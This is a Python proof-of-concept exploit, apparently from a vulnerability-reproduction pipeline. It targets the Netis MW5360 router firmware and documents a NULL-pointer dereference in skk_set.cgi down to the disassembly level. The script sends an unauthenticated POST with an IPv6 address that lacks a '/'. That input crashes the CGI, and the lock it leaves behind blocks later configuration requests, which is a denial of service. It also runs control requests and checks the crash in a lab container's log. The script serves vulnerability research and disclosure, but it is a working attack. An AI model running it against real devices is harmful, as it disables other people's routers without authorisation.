#!/usr/bin/env python3
"""VULN-mw5360-46 — Netis Systems MW5360 V1.0.1.7563 unauthenticated NULL
pointer dereference in skk_set.cgi via the loop_setTbl type 10 (IPv6) branch.
CWE-476 (NULL pointer dereference) -> SIGSEGV, DoS.

Reachability (netis.cgi.mips, MIPS32-LE, base 0x400000, symbols from .dynsym):

  POST /cgi-bin/skk_set.cgi  mode_name=skk_set&time_set=1&ipv6LanIpAddr=...
    -> skk_set 0x419790 -> loop_set 0x4193b4 (CGI_SET_FUNC_MAP 0x43b2a0,
       "time_set" entry @0x43b6c4) -> setTblList 0x41653c
    -> loop_setTbl(params, entry, mib_table /*0x43d5d8*/,
                   pMib /* *(u32*)0x43b8e0 */)                   0x416618

loop_setTbl 0x41552c, descriptor (0x44 bytes) type dispatch at 0x4155d8:
type < 0x12 -> jump table 0x427ac8; **index 10 -> 0x416074**:

    00416074  lw    a0, 0x34($fp)        ; raw form value
    00416078  addiu a1, $zero, 0x2f      ; '/' (0x2f)
    0041607c  jal   strchr
    00416084  sw    v0, 0x3c($fp)
    00416088  lw    t8, 0x3c($fp)
    0041608c  sb    zero, ($t8)          ; <-- NO NULL CHECK after strchr
    00416090  ...
    004160b8..004160c4  inet_pton(AF_INET6, value, $fp+0x199)   (after inet_pton
                        of the prefix length at 0x41609c..0x4160a8)
    004160f8..00416108  memcpy(pMib+offset, $fp+0x198, 0x21)

The `ipv6LanIpAddr` descriptor (libapmib.so MIB table record @ file 0x3c7e4):
type = 10, offset = 0xa890, size = 33.  `ipv6Dns1` (0xa8b8, type 10) and
`ipv6Dns2` (0xa8d9, type 10) are in the same branch.

So: when the form value of a type-10 field contains no '/', strchr returns
NULL and the very next instruction stores a NUL byte at address 0
(`sb zero, (0)`), raising SIGSEGV.  No authentication is required (skk_set
is entered with `login_flag=0`); the CGI's own SIGSEGV handler writes
"./skk_set.cgi(segv_handler+0x40)[0x4071d0]" to /var/log/boa.log, the CGI
dies mid-request (HTTP 200, empty body) and leaves the global lock behind
so subsequent skk_set.cgi requests answer ["LOCK"].

This is NOT VULN-mw5360-41 / VULN-mw5360-42 / VULN-mw5360-23 (those are the
type 16 Base64decode+strcpy branch 0x416020 and the type 2 strcpy branch
0x415ee0 of the same loop), NOT CVE-2026-152159 (type 6 IP-address branch
0x415f8c that strcpy's into the 0x100 stack buffer), and NOT
CVE-2026-76071 (type 12 sscanf %[^,] branch 0x4161e8).  Here the crashing
instruction is the unchecked strchr() result store in the **type 10 (IPv6)**
branch 0x416074..0x41608c.

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState login_flag=0 (no cookie);
  3. control 1: ipv6LanIpAddr="2001:db8::1/64" -> ["SUCCESS"], reads back
     exactly, no segv_handler line;
  4. control 2: a time_set POST without any ipv6 field -> ["SUCCESS"], the
     ipv6LanIpAddr value is unchanged, no segv_handler line;
  5. trigger: ipv6LanIpAddr="2001:db8::1" (no '/') -> HTTP 200 with an EMPTY
     body (the CGI dies before printing the status word) and boa.log gains
     "./skk_set.cgi(segv_handler+0x40)[0x4071d0]";
  6. post-crash: the next skk_set.cgi request answers ["LOCK"] (the dead CGI's
     global lock file is left behind);
  7. boa itself is still alive: GET /login.html -> 200.

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper; on a real device the segfault is
the same).

Usage:
    python3 poc/vuln-mw5360-46-nullderef-settbl-ipv6.py --target http://127.0.0.1:56222
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-46-nullderef-settbl-ipv6.py --target 127.0.0.1 --port 56222
"""
import argparse
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_SET_MARK = "skk_set.cgi(segv_handler"
CONTROL_IPV6 = "2001:db8::1/64"     # value WITH '/' -> strchr succeeds
CONTROL_IPV6_2 = "fd00::1/48"       # second valid value
TRIGGER_IPV6 = "2001:db8::1"        # value WITHOUT '/' -> strchr returns NULL


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    out = (r.stdout or b"").decode("utf-8", "replace")
    for line in out.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        # boa.log carries non-UTF-8 bytes; decode with errors="replace".
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def time_set_post(base, extra, timeout=15):
    """POST a time_set request; `extra` is a dict of additional form fields."""
    params = {
        "mode_name": "skk_set",
        "time_set": "1",
        "app": "sys_time",
        "wl_link": "0",
        "ntpEnabled": "1",
        "CountryStr": "RU",
    }
    params.update(extra)
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def json_field(body, key):
    m = re.search(r'"' + re.escape(key) + r'"\s*:\s*"([^"]*)"', body)
    return m.group(1) if m else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline: no segv record yet -------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0,
               f"segv_count={n0}")

    # --- 2. unauthenticated context -----------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    lf = json_field(body, "login_flag") or "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control 1: IPv6 value WITH '/' -> SUCCESS, readback --------------
    st, body = time_set_post(base, {"ipv6LanIpAddr": CONTROL_IPV6})
    checks.add("control: ipv6LanIpAddr='%s' (has '/') -> [\"SUCCESS\"]" % CONTROL_IPV6,
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    st, state1 = http_request(f"{base}{STATE_QUERY}")
    checks.add("control: ipv6LanIpAddr reads back as the value just set and "
               "no segv_handler line",
               st == 200 and json_field(state1, "ipv6LanIpAddr") == CONTROL_IPV6,
               f"HTTP {st} ipv6LanIpAddr={json_field(state1, 'ipv6LanIpAddr')!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: IPv6 value with '/' adds no segv_handler to boa.log",
               n1 == n0, f"segv_count {n0}->{n1}")

    # --- 3b. control 2: second valid IPv6 value with '/' ---------------------
    st, body = time_set_post(base, {"ipv6LanIpAddr": CONTROL_IPV6_2})
    st2, state1b = http_request(f"{base}{STATE_QUERY}")
    checks.add("control: a second IPv6 value with '/' ('%s') also succeeds and "
               "reads back" % CONTROL_IPV6_2,
               st == 200 and '"SUCCESS"' in body and st2 == 200
               and json_field(state1b, "ipv6LanIpAddr") == CONTROL_IPV6_2,
               f"HTTP {st} readback={json_field(state1b, 'ipv6LanIpAddr')!r}")
    log1b = boa_log(container)
    n1b = log1b.count("segv_handler")
    checks.add("control: second valid IPv6 value adds no segv_handler to boa.log",
               n1b == n1, f"segv_count {n1}->{n1b}")

    # --- 4. control 3: POST without any ipv6 field stays clean ---------------
    st, body = time_set_post(base, {"ntpServIp": "1.1.1.1"})
    st3, state1c = http_request(f"{base}{STATE_QUERY}")
    checks.add("control: time_set POST without any ipv6 field -> [\"SUCCESS\"] and "
               "ipv6LanIpAddr unchanged",
               st == 200 and '"SUCCESS"' in body and st3 == 200
               and json_field(state1c, "ipv6LanIpAddr") == CONTROL_IPV6_2,
               f"HTTP {st} ipv6LanIpAddr={json_field(state1c, 'ipv6LanIpAddr')!r}")
    log1c = boa_log(container)
    n1c = log1c.count("segv_handler")
    checks.add("control: request without ipv6 field adds no segv_handler to boa.log",
               n1c == n1b, f"segv_count {n1b}->{n1c}")

    # --- 5. trigger: IPv6 value WITHOUT '/' -> strchr NULL -> sb zero,(0) ----
    st, body = time_set_post(base, {"ipv6LanIpAddr": TRIGGER_IPV6})
    checks.add("trigger: ipv6LanIpAddr='%s' (no '/') does not return "
               "[\"SUCCESS\"] (CGI dies mid-request)" % TRIGGER_IPV6,
               st == 200 and body.strip() == "",
               f"HTTP {st} body={body[:60]!r}")
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    tail = " | ".join(log2.strip().splitlines()[-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n2 > n1c and SEGV_SET_MARK in log2,
               f"segv_count {n1c}->{n2} tail={tail[:200]}")

    # --- 6. post-crash: next skk_set.cgi request is locked -------------------
    st, body = time_set_post(base, {"ntpServIp": "1.1.1.1"})
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body,
               f"HTTP {st} body={body[:60]!r}")

    # --- 7. boa is still alive -----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200,
               f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi time_set=1 ipv6LanIpAddr="
          "'2001:db8::1' (no '/') -> HTTP 200 empty body, boa.log gains "
          "'./skk_set.cgi(segv_handler+0x40)[0x4071d0]' (loop_setTbl type-10 "
          "branch 0x416074: unchecked strchr() result stored with sb zero,(t8) "
          "at 0x41608c); controls with '/' ('2001:db8::1/64', 'fd00::1/48') and "
          "a POST without ipv6 field -> [\"SUCCESS\"], read back, no segv; "
          "post-crash skk_set -> [\"LOCK\"]; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
